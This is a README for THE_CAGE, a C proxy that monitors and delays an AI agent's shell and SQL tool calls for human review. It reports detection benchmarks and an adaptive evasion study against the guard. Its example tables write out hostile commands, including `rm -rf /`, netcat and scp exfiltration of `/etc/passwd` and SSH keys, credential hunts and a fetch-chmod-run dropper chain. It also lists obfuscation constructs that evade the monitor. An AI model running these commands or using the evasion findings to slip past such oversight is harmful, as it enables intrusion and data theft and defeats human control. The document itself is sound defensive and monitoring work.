# THE_CAGE

Autonomous-AI execution gatekeeper and low-latency quarantine proxy, in pure C99 (POSIX threads, no third-party libraries).

Current engineering and research status: [publication/STATUS.md](publication/STATUS.md).
The tables below include historical measurements; they are not a current-build
certification or evidence of general deployment safety. The current rules load
268 patterns. The research branch starts with an independently logged
[dispatch study](publication/DISPATCH_STUDY.md); publication claims remain unproven.

THE_CAGE sits between an AI agent and the tools it can call over MCP (JSON-RPC 2.0). Every shell or SQL tool call is parsed strictly, de-obfuscated, matched against signatures (and optionally an allowlist), correlated with the session's earlier calls, and then **held for 2000 ms** before it is released. A human can revoke a held command, or release a quarantined session, from a loopback dashboard. Nothing is ever released early.

## Architecture

```
                          +-------------------- THE_CAGE (one process, 3 threads) --------------------+
 AI agent / MCP client    |                                                                            |
 (stdio or TCP)           |  Receiver            Inspector                              Dispatcher     |
        |                 |  poll(), framing     parse -> gate -> canon -> detect ->    holds each     |
        |  JSON-RPC       |  per-client buffers  correlate  (ring buffer in, out)       verified call  |
        +---------------->|  --ingress queue-->  ---------------------------------->    for 2000 ms,   |--> downstream MCP
        |<--- errors -----|<-- error replies (-32001 denied, -32002 rate, -32003 quarantined) ----+     |    tool server
                          |                                                         release queue      |
                          +----------------+-----------------------------------------------------------+
                                           | telemetry events, /api/*
                                  Telemetry thread (127.0.0.1 only)  -->  browser dashboard (ui/)
```

### The five-stage pipeline (per `tools/call`)

| # | Stage | What it does | Source |
|---|-------|--------------|--------|
| 1 | **Frame and parse** | Newline framing, strict RFC 8259 zero-copy parse; duplicate or escaped keys, bad UTF-8, lone surrogates and oversize input are rejected. The server vets batch members together and rejects a batch if any member fails inspection. Only tools classed as shell or SQL are inspected; the tool-name table is configurable. | `mcp_parser.c`, `server.c` |
| 2 | **Session gate** | Per-session rate limit (15 calls/s), and an immediate refusal for a quarantined session. | `hash_table.c` |
| 3 | **Canonicalize** | In place, no allocation: strips quotes and escapes, `$IFS`, ANSI-C `$'..'`, empty expansions, `bash -c` / `eval` / `sudo` wrappers, collapses paths. | `canonicalizer.c` |
| 4 | **Detect** | Aho-Corasick DFA over the rule files (`rules/*.txt`) and a Q16.16 fixed-point Shannon-entropy scan for encoded payloads. In `allowlist` / `hybrid` mode every command segment must also match an approved prefix. | `aho_corasick.c`, `entropy.c`, `allowlist.c` |
| 5 | **Correlate, then quarantine** | A kill-chain state machine scores the order of a session's commands (RECON, DISCOVERY, STAGING, EXEC_EXFIL); scores accumulate and 10 points quarantines the session. Verified commands wait in the Temporal Quarantine Buffer (`CLOCK_MONOTONIC`, 2000 ms) before release. | `fsm.c`, `server.c`, `ring_buffer.c` |

### Kill-chain state machine

Each session keeps `{phase, last_phase_ts, phase_mask}` in its ledger bucket. Every canonical command segment is classified by its command word(s):

| Phase | Examples |
|-------|----------|
| RECON | `whoami` `id` `uname` `ps` `env` `printenv` |
| DISCOVERY | `find` `ls /etc` `netstat` `ss` `cat /etc/passwd` |
| STAGING | `chmod +x` `base64 -d` `curl` `wget` `mkfifo` `gcc` |
| EXEC_EXFIL | `sudo` `nc` `scp` `python` `sh` `bash` `./binary` |

A move **forward** from an active phase within `FSM_WINDOW_SEC` (30 s) earns a bonus from the 5x5 matrix in `src/fsm.c` (RECON to DISCOVERY 2, to STAGING 4, to EXEC 5; DISCOVERY to STAGING 4, to EXEC 5; STAGING to EXEC 10; plus 2 when the full chain was seen). A step out of IDLE is free, so a lone `whoami` is never penalised, and an idle session decays back to IDLE after 30 s. STAGING to EXEC_EXFIL alone reaches the quarantine threshold. Known cost: a legitimate `chmod +x build.sh && ./build.sh` is the same pattern and is flagged (see the ablation results below).

### Policy modes

| `--mode` | A command is allowed when |
|----------|---------------------------|
| `blocklist` (default) | no signature or entropy rule matches |
| `allowlist` | every segment starts with an approved prefix from `--allowlist FILE` |
| `hybrid` | both of the above, so an approved prefix cannot smuggle a known-bad argument |

Segments are split after canonicalization on `;` `|` `||` `&` `&&` newline `` ` `` `$(` `(` `)`. `git status; rm -rf /`, `git status && cat /etc/shadow` (hybrid) and `ls | nc host 4444` are therefore refused, while `cd src && make -j4 && ./test` passes if `cd`, `make` and `./test` are listed. Redirections other than `2>&1` and `>/dev/null` are refused. An allowlist is one prefix per line (`#` comments); prefixes match whole words, so `make` does not approve `makefoo`. SQL tools are matched on the lower-cased query.

## Build and verify

Requires a C99 compiler, `make`, pthreads and Python 3 (tests only). Run everything from the project root, because `./rules` and `./ui` are found relative to it.

```sh
make                 # builds ./the_cage
make strict          # pedantic: -std=c99 -Wall -Wextra -Wpedantic -Wshadow -Wconversion on all sources
make test            # unit, integration and evasion suites
make asan            # same suites under AddressSanitizer + UBSan
make tsan            # same suites under ThreadSanitizer
make valgrind        # same suites under Valgrind (leak-check=full); needs valgrind installed
make cli-test        # drives the real binary over stdio / TCP / HTTP (needs python3)
make cli-test-san    # the same end-to-end suites against ASan and TSan builds of the binary
make bench           # Aho-Corasick scaling benchmark and inspection-latency benchmark
make paper-eval      # ablation study + baseline comparison, writes bench/results/
make fidelity       # canonicalizer vs real bash on generated obfuscation variants (needs bash)
make datasets       # fetch pinned public datasets (needs git + network + PyYAML) and evaluate the dev pool
                    # held-out run (once, rules frozen): python3 -I bench/eval_datasets.py --split test
make adaptive       # query-limited adaptive evasion attack: default vs strict-dynamic vs hybrid (needs bash)
make cache-experiment  # the digest-cache experiment described below (not part of the product)
```

## Running it

```sh
# Proxy an MCP server over stdio (the usual way to put it in front of an agent)
./the_cage --stdio -- npx some-mcp-server

# Same, with the operator dashboard on http://127.0.0.1:8080 (a login link with a token is printed)
./the_cage --stdio --ui 8080 -- some-mcp-server

# TCP audit mode: clients must open with {"cage_auth":"<token>"}; nothing is executed downstream
./the_cage --listen 127.0.0.1:9000

# Ask for a verdict on one command (exit status 0 = allow, 3 = deny); shows the kill-chain phases it contains
./the_cage --inspect "chmod +x x && ./x"

# Validate the rule files and exit
./the_cage --check

# Least-privilege: only approved commands, and known-bad signatures still apply
./the_cage --mode hybrid --allowlist allow.txt --stdio -- some-mcp-server

# Stricter handling of expansions the canonicalizer cannot resolve
./the_cage --strict-dynamic --stdio -- some-mcp-server
```

| Flag | Meaning |
|------|---------|
| `--stdio -- CMD ARGS...` | proxy stdin/stdout to a downstream MCP server |
| `--listen HOST:PORT` | TCP audit mode (token handshake, loopback unless authenticated) |
| `--ui PORT` | loopback dashboard; `--ui-token`, `--ui-dir` |
| `--inspect 'CMD' [--sql]` | verdict for one command |
| `--inspect-batch FILE\|-` | one verdict per line (JSON-escaped text); timing summary as JSON on stderr |
| `--check` | load and validate rules (and the allowlist) |
| `--mode blocklist\|allowlist\|hybrid`, `--allowlist FILE` | policy mode (above) |
| `--tools LIST` | tool names to inspect, e.g. `bash,run_cmd,query_db:sql`; replaces the built-in table |
| `--strict-dynamic` | deny commands containing `$var`, `$(..)`, backticks or `{a,b}` that cannot be resolved |
| `--no-fsm` | turn the kill-chain state machine off |
| `--hold-ms N`, `--per-connection`, `--rules DIR`, `--quiet` | tuning |
| `--listen-token`, `--auth-timeout-ms`, `--no-auth` | TCP authentication |

Built-in inspected tool names: `execute_command`, `bash`, `terminal`, `run_command`, `shell`, `exec` (shell) and `sql_query`, `query_db` (SQL).

### Operator dashboard

Held commands show a countdown dial and a **Revoke** button. The **Sessions** panel shows each client's kill-chain phase and threat score; a quarantined session has a **Release Session** button. Behind it: `GET /api/sessions`, `POST /api/cancel/<id>` and `POST /api/unban?client=<id>` (alias `/api/session/release`). Every state-changing call needs the header `X-Cage: 1`, a loopback `Host`, and the dashboard token.

## Platforms

Linux (developed and tested here), macOS, and Windows through WSL2 (run the Linux build inside WSL2; native Windows is not supported because the code uses POSIX `poll`, sockets and pthreads). On systems without `/proc`, peak-RSS reporting in `bench/compare_baselines.py` falls back to `getrusage`.

## Evaluation

`make paper-eval` writes `bench/results/ablation_summary.csv`, `ablation_groups.csv`, `ablation_sequences.csv`, `ablation.json`, `baseline_comparison.csv` and `baseline_comparison.md`. Everything below was measured by those programs in one run on the development container (Linux x86_64, Python 3.13); latency varies with the machine and the load, so rerun it before quoting numbers.

**Corpus:** 146 attacks in 14 evasion groups and 120 benign developer commands (`tests/corpus.h`), plus 30 held-out benign commands and 14 multi-call sequences. 266 rule patterns.

| Config | TP | FP | TN | FN | Precision | Recall | F1 | Held-out benign FP | Attack sequences caught | Benign sequences flagged | p50 / p95 / p99 (us) |
|--------|----|----|----|----|-----------|--------|----|---|---|---|----------------------|
| C1 AC only | 109 | 0 | 120 | 37 | 1.0000 | 0.7466 | 0.8549 | 0/30 | 1/7 | 0/7 | 0.13 / 0.26 / 0.36 |
| C2 Canonicalizer + AC | 145 | 0 | 120 | 1 | 1.0000 | 0.9932 | 0.9966 | 0/30 | 1/7 | 0/7 | 0.37 / 0.81 / 1.02 |
| C3 + Q16.16 entropy | 146 | 0 | 120 | 0 | 1.0000 | 1.0000 | 1.0000 | 0/30 | 1/7 | 0/7 | 0.39 / 0.89 / 1.09 |
| C3F C3 + kill-chain FSM (extra step) | 146 | 0 | 120 | 0 | 1.0000 | 1.0000 | 1.0000 | 0/30 | 6/7 | 2/7 | 0.55 / 1.27 / 1.61 |
| C4 Full: C3 + FSM + hybrid allowlist | 146 | 3 | 117 | 0 | 0.9799 | 1.0000 | 0.9898 | 23/30 | 7/7 | 3/7 | 0.72 / 1.38 / 1.74 |

Latency is the per-command decision (`cage_inspect_session`), one timed call per sample, 53,200 samples per config; it excludes JSON parsing, queueing and the 2000 ms hold. Maximum latencies are in the CSV but are dominated by scheduler noise and are not meaningful.

How to read it:
- **Canonicalization is what makes signatures work against evasion.** AC-only misses 37 of 146 attacks; the groups it fails on are quotes (2/12 detected), ansi-c (1/5), combo (1/4), path (2/9), empty (4/8) and ifs (5/7). With the canonicalizer, 145/146; the entropy detector catches the last one (an encoded payload).
- **C4's allowlist is derived from the benign list** (86 command prefixes), so its 3 false positives are *not* an estimate of real-world cost. They are `patch -p1 < fix.diff`, `base64 image.png > image.b64` and `xargs -n1 echo < list.txt`, refused because redirections are not approved. The held-out column is the honest cost of an allowlist built for a different workload: 23 of 30 unfamiliar but benign commands are refused.
- **The FSM is the only stage that detects multi-call attacks** (1/7 to 6/7), at the price of flagging two benign sequences (`chmod +x script.sh` then `./script.sh`, and `wget` then `python3 analyze.py`: the same shape as a dropper). The one attack it misses is the slow-and-low sequence whose steps are more than 30 s apart; the full config catches that one only through the allowlist.
- Automaton memory for the shipped rules: **921,890 bytes** (compact byte-class DFA) against **4,919,296 bytes** for an uncompressed 256-pointer trie of the same 2,402 nodes (5.3x).

**Baselines** (`bench/compare_baselines.py`, same rules and corpus, each in its own process):

| Baseline | Recall | FP | Throughput (calls/s) | p50 / p99 latency (us) | Peak RSS (MiB) |
|----------|--------|----|----------------------|------------------------|----------------|
| the_cage (C binary, full canon + AC + entropy) | 1.0000 | 0 | 1,611,627 | 0.428 / 1.295 | 3.5 |
| Python `re`, combined alternation | 0.7466 | 0 | 135,503 | 6.558 / 24.472 | 18.4 |
| Python `re`, one regex per rule | 0.7466 | 0 | 66,563 | 15.270 / 34.405 | 18.0 |
| Guardrail stand-in (**simulated**, local scorer, no network) | 0.3356 | 4 | 1,003,408 | 0.840 / 1.754 | 18.0 |

The Python regex baselines see raw text, so their recall equals the AC-only row (109/146). The guardrail row is a **simulated stand-in, not an LLM**; its latency is local compute only. To measure a real model, run `python3 bench/compare_baselines.py --guardrail http --endpoint URL` against an endpoint that accepts `{"command": "..."}` and answers `{"deny": true|false}`.

### Canonicalizer fidelity (against real bash)

Detection numbers alone cannot say whether the canonicalizer is *right*. `make fidelity` generates seeded
obfuscation variants (`bench/obfuscate.py`: quotes, `$IFS`, empty expansions, ANSI-C quoting, paths, wrappers,
chains, and 2-3 of those composed, plus the dynamic `var`/`brace`/`subst` forms a static pass cannot resolve) and runs
each one under `bash -r` in a sandbox (`tests/fidelity/`): `PATH` points at nothing, every command lookup lands in a
logging handler, and nothing is executed. The argv bash *would* have run is compared with the canonical text:

* **L1** every executed command word is visible in the canonical text;
* **L2** every executed argv appears in it;
* **L3** (metamorphic) the variant canonicalizes to the same text as its plain base command.

Results are in `bench/results/fidelity_summary.md`. For the static techniques L2 is 100% for every technique except
`combo` (99.1%), and 0 of 899 benign variants are denied. The dynamic techniques are reported as failures on purpose
(`var` 1.6%, `brace` 0%, `subst` 66.9% L2): they need runtime evaluation, which is why `--strict-dynamic` exists.
The harness found one real gap while it was being built (residual quoting after nested `eval`/`bash -c` left `${9}` and
`$()` unresolved; combo L2 went from 96.0% to 99.1% after the fix, and the cases are now in `test_phase2.c`).
Variants whose text restricted bash refuses (any command name containing `/`) cannot be observed and are listed as
`restricted` rather than counted.

### Artifact provenance (what is new in the kill-chain layer)

A plain kill-chain FSM treats `curl -o x; chmod +x x; ./x` and `gcc -o a.out m.c; ./a.out` the same, so ordinary
build-and-run sessions get quarantined. THE_CAGE tracks **where an executed file came from**: STAGING commands that
fetch a file (`curl -o X`, `curl -O URL`, `wget URL`) or compile one (`gcc -o X`) record it in the session; a later
EXEC (`./X`, `bash X`, `python3 X`) is linked to it. Running a *fetched* file keeps the full price and the verdict names
it (`kill-chain STAGING->EXEC_EXFIL (runs fetched install.sh)`). Running a file the session *compiled itself* is capped
at 2 points, but only while the session has shown no reconnaissance or discovery; with recon first, the full price
applies. `--no-provenance` switches it off for ablation. The trade-off is real and measured below: a payload compiled
and run with no prior recon is no longer caught.

### Session-level benchmark (stateful attacks)

Per-command tests cannot show whether a guard notices a campaign whose every command looks ordinary.
`bench/session_bench.py` generates 520 labelled sessions (320 attack, 200 benign; seeded), checks that every attack
step is allowed on its own, replays them through the real decision path (`the_cage --inspect-sessions`: policy,
kill-chain FSM, provenance, threat ledger, simulated clock), and scores at session level with bootstrap confidence
intervals and an exact McNemar test. Output: `bench/results/session_benchmark.md` and `.csv` (`make paper-eval` runs it).

Measured (seed 1): fast full chains, noisy chains and local-build-after-recon are caught in 40/40 sessions each by the
stateful run and 0/40 by the stateless run (all attack sessions: 0.3% vs 56.6%, p = 1.31e-54). Provenance cuts benign
sessions denied from 51/200 to 36/200 (`gcc; ./a.out` build flows: 37.5% to 0%). What remains is reported, not hidden:
slow-and-low (gaps beyond the 30 s window) and session-hop (a chain split across session ids) are caught 0/40;
`local-build-only` (compile and run with no recon) drops from 40/40 to 0/40, which is the cost of provenance; and a
download-then-run installer is denied 90% of the time, because it is behaviourally identical to a dropper and only the
host's reputation separates them, which a local guard does not have. Use `--no-fsm` or the allowlist mode if that
trade-off is wrong for your workflow.

### Adaptive black-box attack

`make adaptive` (`bench/adaptive_attack.py`) plays an attacker who sees only allow/deny. For each of the 11 attack commands
that are denied when written plainly it draws up to 2000 random compositions of 1-4 obfuscation techniques (static and
dynamic) and keeps the first candidate that is allowed **and** that bash, in the fidelity sandbox, would still execute
as exactly the same argv (so changing what the command does never counts as an evasion). Candidates the sandbox cannot
verify are counted separately and not as evasions, so the rates are lower bounds. Output: `bench/results/adaptive_attack*.md`.

Measured (seed 1, 2000 queries per command):

| configuration | commands evaded | benign, plain | benign, statically obfuscated (1920) |
|---|---|---|---|
| default (blocklist) | 5 / 11 (45.5%; 1 of 11 with a single query) | 0 / 32 | 5 denied (0.3%) |
| `--strict-dynamic` | 0 / 11 | 0 / 32 | 10 denied (0.5%) |
| hybrid (allowlist + blocklist) | 0 / 11 | 0 / 32 | 903 denied (47.0%) |

Every default-mode evasion used a construct only runtime evaluation can resolve (`{a,b}` brace words, variables, `$()`),
which is why `--strict-dynamic` removes them at almost no cost on static obfuscation. Two caveats: the benign variants are
generated, so the cost of denying real commands that legitimately contain `$VAR` or `$(...)` is not measured here (a
dataset such as NL2Bash would show it); and the hybrid figure is dominated by wrappers and path forms (`sudo`, `env`,
`/bin/ls`) that the example allowlist deliberately does not approve, so it measures the allowlist's strictness, not a defect.
The attack is random search, not an optimiser; a smarter attacker may do better.

### Capability detector (recall without one rule per tool)

Signature rules need one entry per binary, and GTFOBins alone lists hundreds. `src/caps.c` adds structural rules, written in
C99 like the rest, that say what a command does to the machine regardless of which program does it. It scans the canonical
text (so quotes, `$IFS`, wrappers and path tricks are already resolved), splits it into simple commands, looks through
`sudo`/`env`/`timeout`-style wrappers, and checks the operands. Eight classes, each switchable with `--caps`:

| class | fires on |
|---|---|
| `persist` | writes (`>`, `>>`, `tee`, `dd of=`, `cp`/`mv`/`ln`, `sed -i`, `curl -o`, editors, `rm`) to startup, scheduler, auth and shell-profile files |
| `syswrite` | writes into `/etc`, `/usr`, `/bin`, `/lib`, `/boot` (opt-in, see below) |
| `libload` | shared objects loaded from `/tmp`, `./`, `LD_PRELOAD`, `enable -f` |
| `privbit` | setuid/setgid bits, `setcap`, admin-group changes, `chpasswd` |
| `exfil` | uploading a sensitive file (`curl -F file=@/etc/passwd`, `scp ~/.ssh/id_rsa host:`, `cat /etc/x \| nc ...`) |
| `evade` | disabling history, auditing or security services, wiping history or logs |
| `credscan` | recursive credential greps, `find / -name id_rsa`, reading credential stores |
| `shellarg` | a shell path passed as an argument to another program (`tar --to-command /bin/sh`) |

`syswrite` is off by default because it was the only class with a visible false-positive cost on the dev pool (+0.4 points).
`--caps none` turns the detector off, `--caps all` turns everything on.

### Public datasets (independent of the code's own tests)

`bench/datasets.py` pins five public sources by commit and fetches them at run time (nothing is copied into the repository;
NL2Bash and GTFOBins are GPL-3.0, the rest MIT). **Development pool** (rules and detectors were written and tuned on it):
NL2Bash (10.5k human-written shell commands, benign in intent), GTFOBins (shell, file, reverse-shell ... snippets, with
`/path/to/input-file`-style placeholders replaced by concrete attack values so a guard can be asked about them at all) and
Atomic Red Team (Linux/macOS `sh` tests, arguments filled with their defaults). **Held-out test** (never used for tuning; run
once at the end): RedCode-Exec risky scripts (bash categories 1-9, the shell-security scenarios) and the shell steps of
GitHub's starter CI workflows (real benign developer commands).

An earlier version of this protocol used a family-disjoint split inside the pool; that test half was looked at once, so it was
retired and its numbers are superseded. Disclosure: before the capability classes were designed I had looked at one sample
script per RedCode category, so a small amount of design knowledge about that source leaked.

Dev pool, per capability class (`bench/results/datasets_dev_*_caps_ablation.md`; recall of the labelled-attack lines):

| configuration | NL2Bash denied (FP) | GTFOBins recall | Atomic RT recall |
|---|---|---|---|
| no capability detector | 59 / 10492 = 0.6% | 29.0% | 14.1% |
| persist only | 64 = 0.6% | 31.1% | 23.0% |
| syswrite only | 100 = 1.0% | 31.5% | 24.9% |
| shellarg only | 64 = 0.6% | 37.3% | 15.1% |
| evade only / credscan only / libload only / privbit only | 59-61 = 0.6% | 29.0-29.5% | 14.1-16.8% |
| default set (all but syswrite) | 71 = 0.7% | 40.0% | 27.5% |
| all eight | 111 = 1.1% | 40.2% | 30.4% |

Held-out test, one run (`bench/results/datasets_test_*.md`, Wilson 95% intervals):

| configuration | RedCode-Exec recall | CI commands denied (false positives) |
|---|---|---|
| capability detector off | 18 / 268 = 6.7% [4.3, 10.4] | 14 / 323 = 4.3% [2.6, 7.1] |
| default | 53 / 268 = 19.8% [15.4, 25.0] | 15 / 323 = 4.6% [2.8, 7.5] |
| `--strict-dynamic` | 226 / 268 = 84.3% [79.5, 88.2] | 101 / 323 = 31.3% [26.5, 36.5] |

What this says, without spin. The capability detector roughly triples recall on the unseen RedCode scripts (6.7% to 19.8%)
for one extra false positive, and raises dev recall by 11 and 13 points, but recall is still low in absolute terms: most
RedCode scripts read or send data in ways that only the dynamic-expansion rule catches. `--strict-dynamic` catches 84%
but denies about a third of real CI and NL2Bash commands, which use `$VAR` and `$(...)` constantly, so it stays opt-in.
The held-out run also exposed a weakness that was **not** fixed afterwards, to keep the test untouched: 11 of the 15 CI
false positives come from the entropy detector firing on long URLs and package names (`docker.pkg.dev/...`,
`downloads.veracode.com/...`). That is the next thing to fix, and the fix needs a fresh held-out set to be measured honestly.
Some GTFOBins and Atomic lines are setup or harness code (`echo`, `if`, `mkdir`), so recall on them is a lower bound.

### Digest-cache experiment (not adopted)

Phase 8 asked whether an exact-match verdict cache is worth keeping. `bench/experiment_digest_cache.c` tests one: 4096 direct-mapped entries keyed by a 64-bit FNV-1a digest, where a hit also requires equal length and a full `memcmp`, so a collision can never return another command's verdict, and only allowed zero-score commands are stored. On the 120 benign commands repeated 2,000 times (hit rate 225,887 of 240,000) two runs measured p50 0.256 and 0.258 us uncached against 0.051 us cached, and p99 0.570 and 0.641 us uncached against 0.433 and 0.450 us cached. **It was not added**: the saving is about 0.2 us on a decision that is a small part of a pipeline whose mean per-message cost is a few microseconds and whose hold is 2,000,000 us; it helps only on exact repeats of a command string; and it would add state that has to be cleared whenever rules or allowlists are reloaded. Run `make cache-experiment` to reproduce.

## Limits worth knowing

- Signatures cannot enumerate badness. `allowlist` / `hybrid` mode addresses that for operators who can list what the agent needs; the held-out numbers above show what it costs when the list is incomplete.
- The canonicalizer resolves what it can see statically. Constructs that depend on runtime state (`$var`, command substitution) are flagged with `--strict-dynamic` rather than guessed.
- The allowlist treats quoted separators conservatively: after canonicalization `echo "a;b"` looks like two commands and is refused.
- The kill-chain score is cumulative per session until an operator releases it; it does not decay (the FSM phase does).
- Authentication tokens protect the dashboard and TCP listener; there is no TLS. Keep both on loopback or behind a tunnel.
